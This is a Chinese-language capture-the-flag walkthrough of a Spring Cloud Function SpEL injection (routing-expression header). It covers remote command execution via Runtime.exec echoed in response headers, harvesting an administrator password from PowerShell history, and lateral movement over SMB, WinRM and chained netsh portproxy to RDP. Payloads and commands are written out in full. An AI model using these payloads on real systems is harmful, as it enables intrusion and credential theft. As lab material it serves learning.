# 从 SpEL 注入到内网横向
## 1. 入口与无害验证

端口扫描发现目标的 `8080/tcp` 提供 HTTP 服务。首页是在线大小写转换服务，页面暴露 Spring Cloud Function `3.2.2`，表单正常提交到 `/uppercase`。

将请求转向 `/functionRouter`，加入 `spring.cloud.function.routing-expression` 请求头：

```http
POST /functionRouter HTTP/1.1
Content-Type: text/plain
spring.cloud.function.routing-expression: T(java.lang.Thread).sleep(3000)

x
```

响应时间额外增加约 3 秒，说明请求头内容被当作 SpEL 表达式执行。请求可能返回 `500`，原因是表达式返回值不是有效的函数路由名，不影响表达式执行。

## 2. SpEL 回显与第一个 flag

通过 `RequestContextHolder` 获取当前响应对象，将标记写入自定义响应头：

```text
T(org.springframework.web.context.request.RequestContextHolder)
 .currentRequestAttributes().getResponse()
 .setHeader('X-Probe','YES')
```

响应中出现 `X-Probe: YES` 后，说明回显通道成立。
![[屏幕截图 2026-09-07 084316.png]]

目标运行在 Windows 环境，使用 Java NIO 读取 `C:/Users/Administrator/Desktop/flag`，再以 UTF-8 构造字符串写入 `X-Flag`：

```text
T(org.springframework.web.context.request.RequestContextHolder)
 .currentRequestAttributes().getResponse()
 .setHeader('X-Flag',new java.lang.String(
   T(java.nio.file.Files).readAllBytes(
     T(java.nio.file.Paths).get('C:/Users/Administrator/Desktop/flag')
   ),'UTF-8'))
```

第一个 flag：

```text
flag{zNsalcmvD4RwQonXp75f0ICZJUP1Edeb}
```

## 3. 命令执行与凭据获取

通过 `Runtime.exec()` 调用 `cmd.exe /c`，再用 `Scanner` 读取标准输出并写入 `X-Cmd`：

```text
T(org.springframework.web.context.request.RequestContextHolder)
 .currentRequestAttributes().getResponse()
 .setHeader('X-Cmd',new java.util.Scanner(
   (T(java.lang.Runtime).getRuntime().exec(
     new String[]{'cmd.exe','/c','<command>'}))
   .getInputStream(),'GBK').useDelimiter('\\A').next()
   .replace('\\r',' ').replace('\\n',' '))
```

使用 `hostname` 等无害命令确认回显.
![[屏幕截图 2026-09-07 085731.png]]

读取 Windows PowerShell 历史文件：

```text
C:/Users/Administrator/AppData/Roaming/Microsoft/Windows/PowerShell/PSReadLine/ConsoleHost_history.txt
```

历史中出现如下命令模式：

```text
net user Administrator <REDACTED_PASSWORD>
net user
net user idss /del
net user
```

由此获得可复用的本地管理员凭据。
![[屏幕截图 2026-09-07 093714.png]]

## 4. SMB 读取第二个 flag
![[屏幕截图 2026-09-07 094325.png]]

内网主机为 `172.16.0.13`，主机名为 `SERVER-02`。使用已获取的管理员身份建立 IPC$ 会话，再读取 C$ 管理员共享：

```powershell
net use \\\\172.16.0.13\\IPC$ <REDACTED_PASSWORD> /user:SERVER-02\\Administrator
type \\\\172.16.0.13\\C$\\Users\\Administrator\\Desktop\\flag
net use \\\\172.16.0.13\\IPC$ /delete /y
```


第二个 flag：

```text
flag{w8LPEAx9i1m03NGgFzSsldZVe4D5vbRJ}
```

![[屏幕截图 2026-09-07 094926.png]]

## 5. 两级 portproxy 进入 RDP

先把 WinRM 客户端的 TrustedHosts 设置为 `172.16.0.13`，再用 `winrs` 验证跳板机：

```powershell
Set-Item WSMan:\\localhost\\Client\\TrustedHosts -Value 172.16.0.13 -Force
winrs -r:172.16.0.13 -u:SERVER-02\\Administrator -p:<REDACTED_PASSWORD> hostname
```

![[屏幕截图 2026-09-07 100042.png]]

第二个网段中的目标为 `172.17.0.33`（`SERVER-03`），开放 RDP `3389/tcp`。在当前容器和 SERVER-02 各建立一条 3390 端口转发：

```powershell
# 当前容器 -> SERVER-02
netsh interface portproxy add v4tov4 `
  listenaddress=0.0.0.0 listenport=3390 `
  connectaddress=172.16.0.13 connectport=3390

# SERVER-02 -> SERVER-03
netsh interface portproxy add v4tov4 `
  listenaddress=172.16.0.13 listenport=3390 `
  connectaddress=172.17.0.33 connectport=3389

netsh interface portproxy show all
```

通过入口主机的 `3390` 端口连接 RDP，目标账户为 `SERVER-03\\Administrator`。登录后打开 `C:\\Users\\Administrator\\Desktop\\flag`。

第三个 flag：

```text
flag{0DcWgBq62Gyi9f7js415VaUSrYpQItM}
```

![[屏幕截图 2026-09-07 102850.png]]